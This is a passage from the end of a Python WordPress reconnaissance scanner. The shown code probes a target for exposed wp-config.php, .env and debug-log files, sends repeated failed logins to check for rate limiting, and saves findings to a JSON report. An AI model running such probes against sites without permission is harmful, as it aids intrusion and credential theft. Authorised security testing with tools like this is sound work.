        with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as executor:
            list(executor.map(check_plugin, common_plugins))

    # ============================================================
    # CONFIG LEAK DETECTION (from v1.0)
    # ============================================================
    def check_config_leaks(self):
        self.log("Checking for sensitive files...", "header")
        sensitive_files = [
            '/wp-config.php', '/wp-config.php~', '/wp-config.php.bak',
            '/wp-config.php.save', '/wp-config.php.swp', '/wp-config.php.old',
            '/.env', '/.env.local', '/.env.backup', '/debug.log',
            '/wp-content/debug.log', '/wp-admin/install.php',
            '/readme.html', '/license.txt', '/xmlrpc.php',
        ]
        
        for file_path in sensitive_files:
            try:
                r = self.session.get(f"{self.target}{file_path}", timeout=self.timeout, verify=False)
                if r.status_code == 200:
                    if 'DB_PASSWORD' in r.text:
                        self.add_finding("wp-config.php Exposed", "Critical", "wp-config.php is accessible!", f"Path: {file_path}")
                    elif '.env' in file_path:
                        self.add_finding(".env Exposed", "Critical", "Environment file accessible", f"Path: {file_path}")
                    elif 'xmlrpc.php' in file_path:
                        self.add_finding("XML-RPC Enabled", "Medium", "XML-RPC interface enabled", "")
            except: pass

    # ============================================================
    # RATE LIMITING TEST (NEW - addresses previous false positive)
    # ============================================================
    def test_rate_limiting(self):
        """Actually test for rate limiting by making multiple requests"""
        self.log("Testing for rate limiting on login...", "header")
        
        test_url = f"{self.target}/wp-login.php"
        response_times = []
        status_codes = []
        
        for i in range(15):
            try:
                data = {'log': f'testuser{i}', 'pwd': 'wrongpassword'}
                start = time.time()
                r = self.session.post(test_url, data=data, timeout=self.timeout, verify=False)
                elapsed = time.time() - start
                
                response_times.append(elapsed)
                status_codes.append(r.status_code)
                
                # Check for rate limit indicators
                if r.status_code == 429:
                    self.add_finding("Rate Limiting Active", "Info", "HTTP 429 returned after failed attempts", f"After {i+1} requests")
                    self.log("Rate limiting IS active (429 returned)", "success")
                    return True
                elif r.status_code == 403:
                    self.add_finding("IP Blocking Active", "Info", "HTTP 403 returned - possible WAF/block", f"After {i+1} requests")
                    self.log("IP blocking detected", "success")
                    return True
                
                # Check for response time increase (throttling)
                if i > 5 and elapsed > response_times[0] * 3:
                    self.add_finding("Response Time Throttling", "Info", 
                        f"Response time increased from {response_times[0]:.2f}s to {elapsed:.2f}s",
                        "Possible rate limiting via delay")
                    self.log("Response time throttling detected", "success")
                    return True
                    
                time.sleep(0.3)  # Be polite
                
            except requests.exceptions.Timeout:
                self.add_finding("Request Timeout (Possible Rate Limit)", "Info",
                    f"Request timed out after {i+1} failed attempts",
                    "May indicate connection throttling")
                self.log("Timeout after multiple requests - possible throttling", "warning")
                return True
            except Exception as e:
                pass
        
        avg_time = sum(response_times) / len(response_times) if response_times else 0
        self.log(f"No rate limiting detected (avg response: {avg_time:.2f}s)", "warning")
        self.add_finding("No Rate Limiting Detected", "Low",
            f"Made 15 failed login attempts without restriction (avg {avg_time:.2f}s)",
            "Brute force attacks may be viable")
        return False

    # ============================================================
    # REPORT GENERATION
    # ============================================================
    def generate_report(self):
        print(f"\n{WPColors.HEADER}{'='*60}")
        print("WP-RECON-PRO v2.0 FINAL REPORT")
        print(f"{'='*60}{WPColors.ENDC}\n")
        
        print(f"Target: {self.target}")
        print(f"Forms Found: {len(self.forms_found)}")
        print(f"API Endpoints: {len(self.api_endpoints)}")
        print(f"Plugins Found: {len(self.plugins_found)}")
        print(f"Users Found: {len(self.users_found)}")
        print(f"Total Findings: {len(self.findings)}")
        
        if self.findings:
            print(f"\n{WPColors.FAIL}[!] VULNERABILITIES FOUND:{WPColors.ENDC}")
            severity_order = {'Critical': 0, 'High': 1, 'Medium': 2, 'Low': 3, 'Info': 4}
            sorted_findings = sorted(self.findings, key=lambda x: severity_order.get(x['severity'], 5))
            
            for finding in sorted_findings:
                color = {'Critical': WPColors.FAIL, 'High': WPColors.FAIL, 'Medium': WPColors.WARNING, 'Low': WPColors.OKBLUE, 'Info': WPColors.OKCYAN}.get(finding['severity'], WPColors.OKBLUE)
                print(f"\n{color}[{finding['severity']}] {finding['title']}{WPColors.ENDC}")
                print(f"Details: {finding['details']}")
                if finding['evidence']:
                    print(f"Evidence: {finding['evidence'][:400]}...")
        
        report_file = f"wp_recon_v2_report_{urlparse(self.target).netloc}.json"
        with open(report_file, 'w') as f:
            json.dump({
                'target': self.target,
                'forms': self.forms_found,
                'api_endpoints': self.api_endpoints,
                'plugins': self.plugins_found,
                'themes': self.themes_found,
                'users': self.users_found,
                'findings': self.findings
            }, f, indent=2)
        
        print(f"\n{WPColors.OKGREEN}[+] Report saved to: {report_file}{WPColors.ENDC}")

    def run_all(self):
        print(f"{WPColors.HEADER}{'='*60}")
        print("WP-RECON-PRO v2.0: Active Input & API Testing")
        print("Based on 2026 HackerOne Disclosed Vulnerabilities")
        print(f"{'='*60}{WPColors.ENDC}\n")
        
        # Passive recon
        self.detect_wp_version()
        self.enumerate_users()
        self.enumerate_plugins()
        self.check_config_leaks()
        
        # Active testing
        self.crawl_and_find_forms()
        self.test_form_inputs()
        self.discover_api_endpoints()
        self.fuzz_api_parameters()
        self.test_rest_api_batch()
        self.test_graphql_endpoint()
        self.test_cookie_injection()
        self.test_xmlrpc_methods()
        self.test_rate_limiting()
        
        self.generate_report()

def main():
    parser = argparse.ArgumentParser(description='WP-Recon-Pro v2.0: Active WordPress Testing')
    parser.add_argument('target', help='Target WordPress URL')
    parser.add_argument('-t', '--threads', type=int, default=10)
    parser.add_argument('--timeout', type=int, default=10)
    parser.add_argument('--proxy', help='Proxy URL (e.g., http://127.0.0.1:8080)')
    
    args = parser.parse_args()
    
    if not args.target.startswith(('http://', 'https://')):
        print("Error: Target must include http:// or https://")
        sys.exit(1)
    
    recon = WPReconPro(args.target, threads=args.threads, timeout=args.timeout, proxy=args.proxy)
    recon.run_all()

if __name__ == '__main__':
    main()
